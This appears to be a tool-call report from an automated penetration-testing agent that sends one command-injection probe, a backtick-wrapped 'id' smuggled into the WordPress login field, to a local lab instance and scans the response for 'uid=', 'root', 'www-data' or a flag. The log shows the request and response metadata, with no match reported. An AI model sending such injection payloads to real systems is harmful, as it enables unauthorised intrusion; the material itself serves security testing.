# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-9
- **Identifier**: cmdi_test_wp_login_log_param
- **Call ID**: 3EMTUoOm4N83eif00KcaLVxASdg

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: wordpress_test_cookie=WP+Cookie+check'
https: auto
keyword: uid=
method: POST
post-params: log=test%60id%60&pwd=x&wp-submit=Acceder&redirect_to=http%3A%2F%2F127.0.0.1%3A32798%2Fwp-admin%2F&testcookie=1
redirect-times: 0
regexp-match: uid=|root|www-data|flag\{
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32798/wp-login.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32798/wp-login.php)
[info] request packet (426 bytes):
POST /wp-login.php HTTP/1.1
Host: 127.0.0.1:32798
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: wordpress_test_cookie=WP+Cookie+check
Content-Type: application/x-www-form-urlencoded
Content-Length: 126

log=test%2560id%2560&pwd=x&wp-submit=Acceder&redirect_to=http%253A%252F%252F127.0.0.1%253A32798%252Fwp-admin%252F&testcookie=1
[info] remote 127.0.0.1:32798 is open
[info] dns: 175ns, connect: 150.419µs, server: 49.61764ms, total: 50.83379ms
[info] response: HTTP/1.1 200 OK (body size: 6819)
[info] request packet [size:426] saved to /home/djx/yakit-projects/temp/http-request-260215155.txt
[info] response packet [size:7203] saved to /home/djx/yakit-projects/temp/http-response-3617136719.txt
[info] response packet too large (7203 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: uid=
[info] searching regexp pattern: uid=|root|www-data|flag\{
``````````

## STDERR

(empty)
